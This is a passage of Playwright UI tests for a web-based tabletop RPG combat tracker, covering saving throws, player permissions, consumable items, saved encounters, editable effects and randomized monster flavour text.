    a.click('#pad [data-act="asksave"][data-n="2"].add'); p.pg.wait_for_timeout(600)
    check("DC 10" in p.pg.inner_text("#me .meask"), "rider DC shown")
    p.pg.fill("#askin", "12"); p.pg.click('#me [data-f="askt"]'); a.pg.wait_for_timeout(500)
    eq(a.e(f"ui.out[{hero}]"), "rsave", "a total of 12 against a rider DC 10: hit but saved")
    a.e("ui.act=null;renderAll()")
    # a plain request (no action): the player types the total and the DM sees it
    a.select(hero); a.e("ui.more=true;ui.askOpen=true;renderPad()"); a.click('#pad [data-act="asksave"][data-n="2"]'); p.pg.wait_for_timeout(600)
    check("DC" not in p.pg.inner_text("#me .meask"), "no DC without an action")
    p.pg.fill("#askin", "14"); p.pg.click('#me [data-f="askt"]'); a.pg.wait_for_timeout(500)
    check("Hero 14" in a.pg.inner_text("#pad .askres"), "typed total shown on the DM's pad: " + a.pg.inner_text("#pad .askres"))
    p.pg.wait_for_timeout(400); check("Sent: 14" in p.pg.inner_text("#me .meask"), "player sees what was sent")
    check(not p.pg.is_visible("#askv"), "a player asked alone sees only their own banner, not a second box")
    t.pg.wait_for_timeout(300); tv = t.pg.inner_text("#askv")
    check("Constitution saving throw" in tv and "Hero" in tv and "14" in tv, "the table view shows the request and the answer: " + tv)
    secs = p.j("[].map.call(document.querySelectorAll('#me .mesec'),function(x){return x.textContent})")
    order = [x for x in ("Statuses you can switch", "Reaction and spell slots", "Heal yourself or add temp HP", "Change your AC or initiative", "Your saving throws") if x in secs]
    eq([x for x in secs if x in order], order, "player card: statuses, combat resources, HP, AC / initiative, saving throws last")
    check("your saving throws" in p.pg.inner_text("#me").lower() and len(p.pg.query_selector_all("#me .svc rect")) >= 3, "player sees their own save record")
    a.click('[data-act="openadd"]'); a.e("S.tab='data';S.dsec='sess';renderDrawer()")
    rec = a.pg.inner_text("#drawer .svr")
    check("Hero" in rec and "average total" in rec and "passed" in rec, "Data > Session: saving throw record per player: " + rec)
    eq(a.e("S.saveLog.length"), len(a.pg.query_selector_all("#drawer .svr rect")), "one bar per recorded save")
    a.e("ui.drawer=false;renderAll()")
    a.e("S.sess.edit.dc=false;ui.act=null;S.turnId=null;save();renderAll()")
    a.click('[data-act="next"]'); p.pg.wait_for_timeout(600)
    check(not p.pg.query_selector("#me .meask"), "the request ends with the turn")
    # player card: each entry box sits on its own line next to its own Set button
    a.click('[data-act="openadd"]'); a.e("S.tab='data';S.dsec='sess';renderDrawer()")
    dr = a.pg.query_selector("#drawer").bounding_box()
    over = [l.inner_text() for l in a.pg.query_selector_all("#drawer .sesst label") if l.bounding_box()["x"] + l.bounding_box()["width"] > dr["x"] + dr["width"] + 1]
    eq(over, [], "session toggles stay inside the drawer")
    a.e("ui.drawer=false;renderAll()")
    a.e("S.sess.edit.ac=true;S.sess.edit.init=true;save()"); p.pg.wait_for_timeout(600)
    bx = lambda sel: p.pg.query_selector(sel).bounding_box()
    ia, ba, ii = bx("#meac"), bx('#me [data-f="ac"]'), bx("#meinit")
    check(abs(ia["y"] - ba["y"]) < 12 and ii["y"] > ia["y"] + 30, f"AC box and Set AC paired, initiative on its own line: {ia} {ba} {ii}")
    eq(p.pg.input_value("#meac"), str(a.c(hero)["ac"]), "AC box shows the current AC")
    a.e(f"libOf(findC({hero})).acSrc=15;save()"); p.pg.wait_for_timeout(400)
    p.pg.fill("#meac", "20"); p.pg.click('#me [data-f="ac"]'); a.pg.wait_for_timeout(500)
    eq(a.c(hero)["ac"], 20, "player sets AC 20"); p.pg.wait_for_timeout(400)
    p.pg.click('#me [data-f="acreset"]'); a.pg.wait_for_timeout(500)
    eq((a.c(hero)["ac"], a.e(f"libOf(findC({hero})).ac")), (15, 15), "Reset AC goes back to the sheet AC 15, in the library too")
    # rests: healing and slots open on the link whatever the toggles say, back to the toggles when the rest ends
    a.e(f"S.sess.edit.hp=false;S.sess.edit.rs=false;libOf(findC({hero})).parsed=[{{class:'Wizard',level:3}}];var h=findC({hero});h.hp=4;h.temp=3;h.slu={{1:3,2:1}};save()")
    a.click('[data-act="openadd"]'); a.e("S.tab='data';S.dsec='sess';renderDrawer()")
    a.click('#drawer [data-act="rest"][data-k="long"]')
    eq((a.c(hero)["hp"], a.c(hero)["temp"], a.c(hero)["slu"]), (a.c(hero)["max"], 0, {}), "long rest: HP full, temp gone, slots back")
    a.e(f"findC({hero}).hp=5;findC({hero}).slu={{1:2}};save()"); p.pg.wait_for_timeout(600)
    check("long rest" in p.pg.inner_text("#me").lower() and p.pg.query_selector('#me [data-f="go"]'), "player sees the rest and can heal although HP editing is off")
    p.pg.click('#me [data-f="slotback"][data-v="1"]'); a.pg.wait_for_timeout(500)
    eq(a.c(hero)["slu"]["1"], 1, "player regains a slot during the rest")
    a.click('#drawer [data-act="restend"]'); p.pg.wait_for_timeout(600)
    p.e("NET.send({t:'req',p:ME.p,k:ME.k,f:'heal',v:5})"); p.e("NET.send({t:'req',p:ME.p,k:ME.k,f:'slotback',v:1})"); a.pg.wait_for_timeout(400)
    eq((a.c(hero)["hp"], a.c(hero)["slu"]["1"]), (5, 1), "after the rest the toggles apply again")
    check(not p.pg.query_selector('#me [data-f="go"]'), "and the heal wheel is gone")
    a.e("S.sess.edit.hp=true;S.sess.edit.rs=true;ui.drawer=false;save();renderAll()")
    a.e(f"findC({hero}).rx=false;save()"); p.pg.wait_for_timeout(400); p.pg.click('#me [data-f="rx"]'); t.pg.wait_for_timeout(600)
    check("used their reaction" in t.pg.inner_text("#feed"), "player actions show in the feed")
    t.e("S.feed=[{r:1,h:'<img src=x><b class=y>bold</b><a href=z>link</a>'}];renderFeed()")
    eq(t.pg.inner_html("#feed .fi"), "<b>bold</b>link", "feed keeps only plain bold / italic on other devices")
    a.pg.click('[data-act="openadd"]'); a.e("S.tab='data';S.dsec='sess';renderDrawer()")
    check(a.pg.query_selector('[data-act="sesstog"][data-k="hp"]') and "view=player" in a.pg.inner_text("#drawer"), "Data tab shows toggles and links")
    for _ in range(2):  # bug D1: a tap on the box itself must change it
        sel = '#drawer input[data-act="sesstog"][data-k="hp"]'
        was = a.pg.is_checked(sel); a.click(sel)
        eq((a.pg.is_checked(sel), a.e("!!sessOf().edit.hp")), (not was, not was), "player HP toggle follows a tap")
    eq(a.errors + t.errors + p.errors, [], "errors:")


@test
def playtest1_attribution_deathsaves_sizing(b):
    """Play test 1: player damage/healing named on the table line, death saves on tokens, one-tap status, 44 px combat targets."""
    a = App(b, 1024, 768, query="?net=local")
    hero = a.pc("Hero", ac=15, hp=20); pal = a.pc("Pal", ac=14, hp=10); a.mon("mm-goblin-warrior", 1)
    gob = a.e("S.list[2].id")
    a.e(f"findC({hero}).init=20;findC({pal}).init=10;findC({gob}).init=5;save()"); a.click('[data-act="next"]')
    a.select(gob); a.pad("dmg", 3, "slashing")
    check(a.e("S.ann.h").startswith("<b>Hero</b> \u2192 <b>Goblin Warrior"), "player attack on a monster is on the table line, named: " + a.e("S.ann.h"))
    check("Hero \u2192 Goblin" in a.e("S.logs[S.logs.length-1].e.map(function(x){return x[2]}).join('|')"), "log names the source")
    a.select(pal); a.pad("heal", 2)
    check(a.e("S.ann.h").startswith("<b>Hero</b> \u2192 <b>Pal</b>"), "healing is attributed to the player whose turn it is")
    a.select(hero); a.pad("dmg", 1)
    check(a.e("S.ann.h").startswith("<b>Hero</b>:"), "no arrow when a creature only affects itself")
    a.select(pal); a.pad("dmg", 10); a.e(f"dsAct(findC({pal}),'dsF');save();renderBoard()")
    row = f'#tbl tr[data-id="{pal}"] '
    sv, fl = a.pg.query_selector_all(row + ".dsr")
    b1, b2 = sv.bounding_box(), fl.bounding_box()
    check(b1["height"] < 50 and b2["height"] < 50 and b2["y"] > b1["y"] + 10, f"death saves: Saves and Fails on one row each: {b1} {b2}")
    bt = [x.bounding_box() for x in a.pg.query_selector_all(row + ".dsb button")]
    check(abs(bt[0]["y"] - bt[1]["y"]) < 4 and abs(bt[2]["y"] - bt[3]["y"]) < 4 and bt[2]["y"] > bt[0]["y"], "death save buttons in a 2 x 2 grid")
    check("Fails 1" in a.pg.inner_text("#strip"), "death saves shown on the initiative token")
    eq(a.j(f"tableSnap().list.find(function(c){{return c.id==={pal}}}).ds"), {"s": 0, "f": 1}, "death saves sent to the table view")
    a.e("ui.sel={};renderBoard()"); a.pg.eval_on_selector(f'tr.r[data-id="{gob}"] [data-act="rowst"]', "e=>e.click()")  # JS click: a toast can briefly cover the row
    check(a.pg.query_selector("#pad .menu") and a.e(f"!!ui.sel[{gob}]"), "+ Status on a row opens the status menu for it in one tap")
    a.e("ui.menu=false;ui.sel={};S.turnId=" + str(gob) + ";renderBoard()")
    small = a.j("[].slice.call(document.querySelectorAll('#turn .a .tg,#turn .th button,#pad .mi,#tbl .chip')).filter(function(x){return x.offsetParent&&x.getBoundingClientRect().height<40}).map(function(x){return x.className+':'+x.getBoundingClientRect().height})")
    eq(small, [], "combat buttons at least 40 px high on the iPad")
    check(a.e("document.querySelector('#turn .a .tg').getBoundingClientRect().height") >= 44, "Use buttons are 44 px")
    a.e("sessStart();renderBar()"); a.click('[data-act="sessopen"]')
    check(a.pg.query_selector('#drawer [data-act="sesstog"]'), "toolbar session button opens the player toggles")
    eq(a.e("document.getElementById('drawer').scrollTop"), 0, "📡 opens Session at the top (Player permissions first)")
    check(not a.errors, a.errors)


@test
def consumables_on_player_card(b):
    """Equipment reference (SRD) and tap-to-use consumables on the player's turn card."""
    a = App(b, 1024, 768)
    hero = a.pc("Hero", ac=15, hp=20); a.mon("mm-goblin-warrior", 1); gob = a.e("S.list[1].id")
    a.e(f"var l=libOf(findC({hero}));l.abil={{dex:14}};l.pb=2;l.items=[{{n:'Potion of Healing',q:2}},{{n:\"Alchemist's Fire (flask)\",q:1}},{{n:'Rope',q:1}}];findC({hero}).init=20;findC({gob}).init=5;save()")
    a.click('[data-act="next"]'); a.pg.wait_for_function("window.__e('!!(REF&&REF.items&&REF.items.length)')")
    a.e("ui.pcItOpen=true;renderTurn()"); txt = a.pg.inner_text("#turn .pcit")
    check("2 carried" in txt and "Rope" not in txt and "Holy Water" in txt, "carried consumables first, then the common ones: " + txt[:120])
    a.e("ui.pcItOpen=true;renderTurn()"); a.click('#turn [data-act="pitem"][data-s="Acid"]')
    eq(a.j("[ui.act.d.kind,ui.act.d.save.dc,ui.act.d.save.ab,ui.amt,ui.dtype]"), ["save", 12, 1, 7, "acid"], "Acid: DC 8 + Dex + PB Dexterity save, 2d6 Acid preloaded")
    hp0 = a.c(gob)["hp"]; a.click(f'#pad [data-act="tsel"][data-id="{gob}"]') if a.pg.query_selector(f'#pad [data-act="tsel"][data-id="{gob}"]') else a.e(f"ui.sel[{gob}]=true;renderBoard()")
    a.click('#pad [data-act="papply"]')
    eq(a.c(gob)["hp"], max(0, hp0 - 7), "failed save takes the damage")
    check("Acid" in a.e("S.ann.h") and "Hero" in a.e("S.ann.h"), "table line names the item and the player")
    a.e(f"findC({hero}).hp=5;save();renderBoard()"); a.click('#turn [data-act="pitem"][data-s="Potion of Healing"]')
    check(a.e(f"!!ui.sel[{hero}]&&ui.dtype==='heal'&&ui.amt===7"), "potion: the drinker is preselected, heal 7 preloaded")
    a.click('#pad [data-act="papply"]'); eq(a.c(hero)["hp"], 12, "potion heals")
    a.click('#turn [data-act="pitem"][data-s="Alchemist\'s Fire"]'); check(a.e("!!ui.pend.Burning"), "Alchemist's Fire preloads Burning"); a.click('#pad [data-act="actx"]')
    a.e("actBegin(S.list[0],itemData('Potion of Heroism',S.list[0]),'x',{a:'item'});renderBoard()"); a.e(f"ui.sel[{hero}]=true;renderBoard()"); a.click('#pad [data-act="papply"]')
    check(a.c(hero)["temp"] == 10 and "Blessed" in a.c(hero)["conds"] and "Concentrating" not in a.c(hero)["conds"], "Potion of Heroism: 10 temp HP and Bless without concentration")
    a.click('#turn [data-act="pitempoi"]'); eq(a.e("document.querySelectorAll('#turn .poil button').length"), 14, "14 named poisons under Poisons")
    a.e(f"findC({gob}).hp=50;findC({gob}).max=50;save()"); a.click('#turn [data-act="pitem"][data-s="Purple Worm Poison"]')
    eq(a.j("[ui.act.d.save.dc,ui.act.d.save.ab,ui.act.d.succ,ui.amt,ui.dtype]"), [21, 2, "half", 35, "poison"], "Purple Worm Poison: DC 21 Con, 10d6, half on a save")
    a.e(f"ui.sel[{gob}]=true;ui.out[{gob}]='save';renderBoard()"); a.click('#pad [data-act="papply"]'); eq(a.c(gob)["hp"], 50 - 17, "a successful save takes half")
    a.click('#turn [data-act="pitem"][data-s="Essence of Ether"]'); check(a.e("ui.pend.Poisoned&&ui.pend.Unconscious"), "Essence of Ether preloads Poisoned and Unconscious"); a.click('#pad [data-act="actx"]')
    a.click('#turn [data-act="pitem"][data-s="Antitoxin"]')
    check("Poisoned" in a.pg.inner_text("#drawer") and a.e("!ui.act"), "an item without an effect opens its rules text")
    a.e("ui.ref=null;ui.rq='holy';ui.rk='';renderDrawer()"); check("Holy Water" in a.pg.inner_text("#refl"), "search finds equipment")
    a.e("ui.rq='';ui.rk='item';renderDrawer()"); check(a.e("document.querySelectorAll('#refl button').length") >= 100, "Equipment filter lists the items")
    a.e("ui.rk='';renderDrawer()"); check("Caltrops" not in a.pg.inner_text("#refl"), "default list stays spells and conditions")
    eq(a.j("Object.keys(ITEMFX).filter(function(k){return !itemRef(k)||ITEMFX[k].st&&ITEMFX[k].st.some(function(x){return itemData(k,S.list[0]).st.indexOf(x)<0})})"), [], "every item effect matches an SRD item and known statuses")
    check(not a.errors, a.errors)


@test
def drawer_checkboxes_respond_to_taps(b):
    """Bug D1: tapping a checkbox in the Data tab did nothing (the drawer was redrawn before the box's change reached it)."""
    a = App(b, 1024, 768)
    a.click('[data-act="openadd"]'); a.e("ui.genOpen=true;S.tab='data';S.dsec='enc';renderDrawer()")
    for k, read in (("namer", "!!S.namer"), ("quirk", "!!S.quirk"), ("fresh", "!!genOpt().fresh"), ("tw", "!!genOpt().tw")):
        sel = f'#drawer input[data-act="genchk"][data-k="{k}"]'
        for _ in range(2):
            was = a.pg.is_checked(sel); a.click(sel)
            eq(a.pg.is_checked(sel), not was, f"{k}: the box changes when tapped")
            eq(a.e(read), not was, f"{k}: the setting follows the box")
    a.e("openData('sess')")
    sel = '#drawer input[data-act="lootconv"]'
    was = a.pg.is_checked(sel); a.click(sel)
    eq(a.pg.is_checked(sel), not was, "treasure gems box changes when tapped"); eq(a.e("S.lootConv"), not was, "and the setting follows")


@test
def namer_and_own_name_where_monsters_are_added(b):
    """FB1 / FB2: the namer switch sits in Add > Monsters, and a group can get its own name (Scouts as "Lizardfolk")."""
    a = App(b, 1024, 768)
    a.click('[data-act="openadd"]'); a.e("S.sub='monsters';ui.q='scout';renderDrawer()")
    a.click('#drawer input[data-act="genchk"][data-k="namer"]'); eq(a.e("!!S.namer"), True, "namer switch in the Add panel")
    a.pg.fill("#asname", "Lizardfolk"); a.e("ui.qty['mm-scout']=3")
    a.click('#drawer [data-act="addmon"][data-m="mm-scout"]')
    names = a.j("S.list.filter(function(c){return c.monId==='mm-scout'}).map(function(c){return c.name})")
    check(len(names) == 3 and len(set(names)) == 3 and all(n.endswith(" Lizardfolk") and n != "Lizardfolk" for n in names), f"adjective + own name: {names}")
    eq(a.e("ui.asName"), "", "the own name is used for one group only")
    a.click('#drawer [data-act="addmon"][data-m="mm-scout"]')
    eq(a.e("S.list[S.list.length-1].name"), "Scout", "next Scout keeps its own name and the Lizardfolk are left alone")
    a.click('#drawer input[data-act="genchk"][data-k="namer"]'); a.pg.fill("#asname", "Guard")
    a.click('#drawer [data-act="addmon"][data-m="mm-scout"]'); eq(a.e("S.list[S.list.length-1].name"), "Guard", "one with an own name, namer off")
    a.pg.fill("#asname", "Guard"); a.click('#drawer [data-act="addmon"][data-m="mm-scout"]')
    eq(a.j("S.list.slice(-2).map(function(c){return c.name})"), ["Guard 1", "Guard 2"], "a second Guard numbers both")
    eq(a.errors, [], "errors:")



@test
def info_buttons_open_and_close(b):
    """Short option names in Add > Monsters; the "i" button opens a small info window, × / Escape close it, the box stays unticked."""
    a = App(b, 390, 844)
    a.click('[data-act="openadd"]'); a.e("S.sub='monsters';S.namer=false;renderDrawer()")
    lab = a.e("$('#drawer input[data-k=namer]').closest('label').textContent")
    eq(lab, "Adjective names", "short label")
    a.click('#drawer [data-act="tip"][data-k="namer"]')
    eq(a.e("!$('#tip').hidden"), True, "info window open")
    check("Mean Ogre" in a.e("$('#tip').textContent"), "info text shown")
    eq(a.e("!!S.namer"), False, "the info button does not tick the box")
    a.click("#tip .x"); eq(a.e("$('#tip').hidden"), True, "× closes it")
    a.click('#drawer [data-act="tip"][data-k="asname"]'); a.pg.keyboard.press("Escape"); eq(a.e("$('#tip').hidden"), True, "Escape closes it")
    eq(a.errors, [], "errors:")

@test
def prep_save_changes_and_clear_monsters(b):
    """FB3 / FB5: clear monsters but keep the party; save, load, edit and save changes back; save and clear in one tap."""
    a = App(b, 1024, 768)
    a.pc("Hero"); a.pc("Sage"); a.mon("mm-goblin-warrior", 2)
    a.click('[data-act="openadd"]'); a.e("S.tab='data';S.dsec='enc';renderDrawer()")
    pcs = lambda: a.e("S.list.filter(function(c){return c.kind==='pc'}).length")
    mons = lambda: a.e("S.list.filter(function(c){return c.kind!=='pc'}).length")
    a.pg.fill("#encname", "Goblin camp"); a.click('#drawer [data-act="encsaveclr"]')
    eq((pcs(), mons(), a.e("S.enc.length")), (2, 0, 1), "Save and clear: saved, monsters gone, players stay")
    a.mon("mm-ogre", 1); a.click('#drawer [data-act="encclr"]')
    eq((pcs(), mons()), (2, 0), "Clear monsters keeps the party")
    a.click('[data-act="undo"]'); eq(mons(), 1, "one Undo brings them back")
    a.click('#drawer [data-act="encclr"]')
    a.click('#drawer [data-act="encload"][data-i="0"]')
    check("Goblin camp" in a.pg.inner_text("#drawer") and a.pg.query_selector('#drawer [data-act="encupd"]'), "Save changes offered for the loaded encounter")
    t0 = a.pg.query_selector("#drawer .encon > div").bounding_box(); b0 = a.pg.query_selector('#drawer [data-act="encupd"]').bounding_box()
    check(b0["y"] >= t0["y"] + t0["height"] - 1 and t0["height"] < 40, f"title on one line, buttons below it: {t0} {b0}")
    a.mon("mm-ogre", 1); a.click('#drawer [data-act="encupd"]')
    eq((a.e("S.enc.length"), a.e("S.enc[0].list.length"), a.e("S.enc[0].name")), (1, 3, "Goblin camp"), "changes overwrite the same encounter")
    a.click('#drawer [data-act="encupdclr"]'); eq((pcs(), mons()), (2, 0), "Save changes and clear keeps the party")
    check(not a.pg.query_selector('#drawer [data-act="encupd"]'), "after clearing, nothing is loaded")
    eq(a.errors, [], "errors:")


@test
def effect_edit_from_board(b):
    """FB4: an effect on the board can be edited like a monster (Edit opens the effect form filled in; Save changes)."""
    a = App(b, 1024, 768)
    a.pc("Hero")
    a.click('[data-act="openadd"]'); a.e("S.tab='add';S.sub='effects';renderDrawer()")
    a.pg.fill("#fxname", "Falling rocks"); a.pg.fill("#fxinit", "20"); a.pg.fill("#fxdd", "2d6")
    a.click('#drawer [data-act="addfx"]')
    fid = a.e("S.list.find(function(c){return c.kind==='fx'}).id")
    a.click(f'#tbl tr[data-id="{fid}"] [data-act="fxedit"]')
    eq((a.pg.input_value("#fxname"), a.pg.input_value("#fxinit"), a.pg.input_value("#fxdd")), ("Falling rocks", "20", "2d6"), "form filled from the effect")
    check("Save changes" in a.pg.inner_text("#drawer"), "button says Save changes")
    a.pg.fill("#fxname", "Rockslide"); a.pg.fill("#fxinit", "10"); a.pg.fill("#fxdd", "3d6")
    a.click('#drawer [data-act="addfx"]')
    fx = a.j("S.list.filter(function(c){return c.kind==='fx'})")
    eq((len(fx), fx[0]["id"], fx[0]["name"], fx[0]["init"], fx[0]["dd"]), (1, fid, "Rockslide", 10, "3d6"), "the same effect is changed, not a second one added")
    check("Add effect" in a.pg.inner_text("#drawer"), "form is back to adding")
    a.click('[data-act="undo"]'); eq(a.e(f"findC({fid}).name"), "Falling rocks", "Undo restores the old effect")
    eq(a.errors, [], "errors:")


@test
def added_actions_are_usable(b):
    """FB6: actions added with ✎ (monsters and players) become cards with Use, typed loosely; "Reads as" shows what was understood."""
    a = App(b)
    g = a.mon("mm-goblin-warrior")[0]; h = a.pc("Hero")
    # loose typing: "+4 to hit", dice without the average, lower-case type
    eq(a.e("exNorm('+4 to hit, range 150/600 ft. Hit: 1d8+2 piercing')"),
       "Ranged Attack Roll: +4, range 150/600 ft. Hit: 6 (1d8 + 2) Piercing damage", "typing slips are read the stat-block way")
    eq(a.e("exReads({t:'a',n:'Longbow',d:'+4 to hit, range 150/600 ft. Hit: 1d8+2 piercing'})"), "Attack +4 (ranged) · Hit: 1d8+2 piercing", "Reads as")
    check(a.e("exReads({t:'a',n:'Wave',d:'it waves'})").startswith("Text only"), "plain text says so and shows the format")
    a.e(f"findC({g}).x=[{{t:'a',n:'Longbow',d:'+4 to hit, range 150/600 ft. Hit: 1d8+2 piercing'}},{{t:'b',n:'Fire Spit (Recharge 5-6)',d:'Dexterity Saving Throw: DC 12. Failure: 2d6 fire damage. Success: Half damage.'}}]")
    A = a.j(f"actsOf(monFor(findC({g}))).map(function(p){{return [p.key,p.n,p.kind,p.rech]}})")
    check(["a2", "Longbow", "atk", None] in A and ["b1", "Fire Spit", "save", "5–6"] in A and A[0][1] == "Scimitar", f"added after the stat block's own: {A}")
    a.e(f"findC({g}).hideBase=true"); eq(a.j(f"actsOf(monFor(findC({g}))).map(function(p){{return p.n}})"), ["Longbow", "Fire Spit"], "hide the stat block's actions")
    a.e(f"findC({g}).hideBase=false;findC({h}).x=[{{t:'a',n:'Shortsword',d:'Melee Attack Roll: +5, reach 5 ft. Hit: 1d6+3 Piercing'}}]")
    a.e(f"S.list.forEach(function(c){{c.init=c.id==={g}?20:5}});renderBoard()")
    a.click('[data-act="next"]'); a.e("ui.cardOpen=true;renderBoard()")
    check(a.pg.query_selector('#turn [data-act="use"][data-i="a2"]') and "Longbow" in a.pg.inner_text("#turn"), "monster turn card: Use on the added Longbow")
    a.click('#turn [data-act="use"][data-i="a2"]'); eq(a.e("ui.act && ui.act.n"), "Longbow", "Use starts targeting like a stat-block attack")
    a.e("ui.act=null;renderPad()")
    a.click('[data-act="next"]'); eq(a.e("S.turnId"), h, "player's turn")
    a.e("ui.cardOpen=true;renderBoard()")
    check(a.pg.query_selector('#turn [data-act="use"][data-i="a0"]') and "Shortsword" in a.pg.inner_text("#turn"), "player turn card: Use on the added Shortsword")
    a.click('#turn [data-act="use"][data-i="a0"]'); eq(a.e("ui.act && ui.act.n"), "Shortsword", "player attack starts targeting")
    a.e("ui.act=null;renderPad()")
    # editor: Reads as follows typing
    a.e(f"S.edit={g};S.tab='edit';ui.drawer=true;renderDrawer()")
    a.pg.fill('#drawer textarea[data-ex="d"][data-i="0"]', "+6 to hit, reach 5 ft. Hit: 2d6 slashing")
    eq(a.pg.inner_text("#exr0"), "Attack +6 (melee) · Hit: 2d6 slashing", "Reads as updates while typing")
    eq(a.errors, [], "errors:")


@test
def quirk_in_editor(b):
    """Morale and quirk line can be seen and changed in ✎ (DM only)."""
    a = App(b)
    g = a.mon("mm-goblin-warrior")[0]
    a.e(f"findC({g}).q='Morale: Flees when Bloodied';S.edit={g};S.tab='edit';ui.drawer=true;renderDrawer()")
    eq(a.pg.input_value('#drawer textarea[data-ed="q"]'), "Morale: Flees when Bloodied", "shown in the editor")
    a.pg.fill('#drawer textarea[data-ed="q"]', "Quirk: sings"); a.pg.dispatch_event('#drawer textarea[data-ed="q"]', "change")
    eq(a.e(f"findC({g}).q"), "Quirk: sings", "edited")
    a.click('#drawer [data-act="qroll"]'); check(a.e(f"findC({g}).q").startswith("Morale: "), "new random line")
    a.pg.fill('#drawer textarea[data-ed="q"]', ""); a.pg.dispatch_event('#drawer textarea[data-ed="q"]', "change")
    eq(a.e(f"findC({g}).q === undefined"), True, "blank removes it")
    check("Morale" not in a.e("JSON.stringify(tableSnap())"), "never sent to the table view")
    eq(a.errors, [], "errors:")


@test
def flavour_lists_are_large_and_do_not_repeat(b):
    """Morale / tactic / quirk lines, twists and random effects: big enough for 4 encounters x 8 monsters, no repeats, valid fields."""
    a = App(b, 1024, 768)
    sizes = a.j("{m:MORALE.length,t:TACTIC.length,q:QUIRK.length,mb:MORALE_BEAST.length,tb:TACTIC_BEAST.length,qb:QUIRK_BEAST.length,"
                "mm:MORALE_MINDLESS.length,tm:TACTIC_MINDLESS.length,qm:QUIRK_MINDLESS.length,tw:TWEFFECTS.length,fx:FXRAND.length}")
    for k, lo in (("m", 40), ("t", 40), ("q", 80), ("mb", 32), ("tb", 32), ("qb", 32), ("mm", 20), ("tm", 20), ("qm", 20), ("tw", 80), ("fx", 60)):
        check(sizes[k] >= lo, f"{k}: {sizes[k]} entries, want at least {lo}")
    dup = a.j("[MORALE,TACTIC,QUIRK,MORALE_BEAST,TACTIC_BEAST,QUIRK_BEAST,MORALE_MINDLESS,TACTIC_MINDLESS,QUIRK_MINDLESS].map(function(L){"
              "return L.length-new Set(L.map(function(x){return x.toLowerCase()})).size})")
    eq(dup, [0] * 9, "no duplicate entries")
    eq(a.e("TWEFFECTS.length-new Set(TWEFFECTS.map(function(e){return e.n})).size"), 0, "effect names are unique")
    rare = a.e("MORALE.filter(function(x){return /to the end|last breath|to the death/i.test(x)}).length/MORALE.length")
    check(0 < rare <= 0.06, f"fight-to-the-end morale is rare: {rare}")
    # 32 thinking monsters (4 encounters x 8): no morale, tactic or quirk repeats
    for kind, mid in (("mind", "mm-bandit"), ("beast", "mm-wolf")):
        a.e("S.bags={}")
        L = a.j(f"(function(){{var m=MON.find(function(x){{return x.id==='{mid}'}}),o=[];for(var i=0;i<32;i++)o.push(quirkLine(m));return o}})()")
        parts = [x.split(" \u00b7 ") for x in L]
        for i, lab in enumerate(("Morale", "Tactic", "Quirk")):
            col = [p[i] for p in parts]
            check(all(c.startswith(lab + ": ") for c in col), f"{kind}: {lab} label")
            eq(len(set(col)), 32, f"{kind}: no {lab} repeats in 32 monsters")
        check(all("{loot}" not in x for x in L), "loot placeholder filled")
    check("about 150 gp" in a.e("lootOffer('5')") and "about 5 gp" in a.e("lootOffer('1/4')"), "offers scale with CR")
    zl = a.e("quirkLine(MON.find(function(x){return x.id==='mm-zombie'}))")
    check(any(x in zl for x in a.j("MORALE_MINDLESS")), f"mindless creatures use their own list: {zl}")
    # effects: valid fields, 12 random effects all different
    bad = a.j("TWEFFECTS.filter(function(e){var f=e.fx||{};return e.t.length>200||(f.st&&CONDS.concat(GEN).indexOf(f.st)<0)||(f.dt&&DTYPES.indexOf(f.dt)<0)||(f.sv&&!/^[0-5]$/.test(f.sv))}).map(function(e){return e.n})")
    eq(bad, [], "effect fields are valid statuses, damage types, saves; text fits the note box")
    a.e("S.bags={}")
    names = a.j("(function(){var o=[];for(var i=0;i<12;i++)o.push(randomEffect().name);return o})()")
    eq(len(set(names)), 12, "12 random effects in a row, all different")
    check(not any(a.e(f"TWEFFECTS.some(function(e){{return e.n==={json.dumps(n)}&&e.s}})") for n in names), "social twists are not random effects")
    # buttons: Random effect fills the form; quirk switch in Add > Monsters
    a.click('[data-act="openadd"]'); a.e("S.tab='add';S.sub='effects';renderDrawer()")
    a.click('#drawer [data-act="fxrand"]')
    check(a.pg.input_value("#fxname") and a.pg.input_value("#fxinit"), "Random effect fills name and initiative")
    a.click('#drawer [data-act="addfx"]'); eq(a.e("S.list.filter(function(c){return c.kind==='fx'}).length"), 1, "and it can be added")
    a.e("S.sub='monsters';S.quirk=false;renderDrawer()")
    a.click('#drawer input[data-act="genchk"][data-k="quirk"]'); eq(a.e("!!S.quirk"), True, "quirk switch in Add > Monsters")
    a.e("addMon('mm-scout',1)"); check(a.e("S.list[S.list.length-1].q||''").startswith("Morale: "), "a single added monster gets a line too")
    eq(a.errors, [], "errors:")


@test
def status_chip_opens_rules(b):
    """A status chip's name opens the rule (condition or spell); × still removes the status."""
    a = App(b)
    g = a.mon("mm-goblin-warrior")[0]
    a.e(f"refLoad();findC({g}).conds=['Blessed','Prone','Raging'];")
    a.pg.wait_for_function("() => window.__e('REF && !REF.loading && REF.spells.length > 0')")
    a.e("renderBoard()")
    row = f'#tbl tr[data-id="{g}"]'
    a.click(f'{row} [data-act="spl"][data-n="Bless"]')
    eq((a.e("S.tab"), a.e("ui.ref")), ("ref", "Bless"), "Bless chip opens the Bless spell")
    check("Bless" in a.pg.inner_text("#drawer"), "spell text shown")
    a.click(f'{row} [data-act="spl"][data-n="Prone"]'); eq(a.e("ui.ref"), "Prone", "Prone chip opens the condition")
    check(not a.pg.query_selector(f'{row} [data-act="spl"][data-n="Rage"]'), "a class feature without an entry is plain text")
    a.click(f'{row} [data-act="cond"][data-c="Blessed"]')
    eq(a.j(f"findC({g}).conds"), ["Prone", "Raging"], "× removes the status")
    a.e(f"S.list.forEach(function(c){{c.init=20}});S.turnId={g};ui.cardOpen=true;renderBoard()")
    a.click('#turn [data-act="spl"][data-n="Prone"]'); eq(a.e("ui.ref"), "Prone", "turn card chips open rules too")
    eq(a.errors, [], "errors:")


@test
def added_spells_read_and_cast(b):
    """Reads as lists the spells it found and flags unknown ones; a single cast can carry its own DC, or use the Spellcasting entry's."""
    a = App(b)
    g = a.mon("mm-goblin-warrior")[0]
    a.e("refLoad()"); a.pg.wait_for_function("() => window.__e('REF && !REF.loading && REF.spells.length > 0')")
    sc = "The goblin casts one of the following spells (spell save DC 12, +4 to hit with spell attacks): At Will: Fire Bolt 1/Day Each: Hold Person, Hexx"
    eq(a.e(f"exReads({{t:'a',n:'Spellcasting',d:{json.dumps(sc)}}})"),
       "Spellcasting (DC 12, +4 to hit): Fire Bolt, Hold Person · not found: Hexx (check the spelling)", "spell list read, typo flagged")
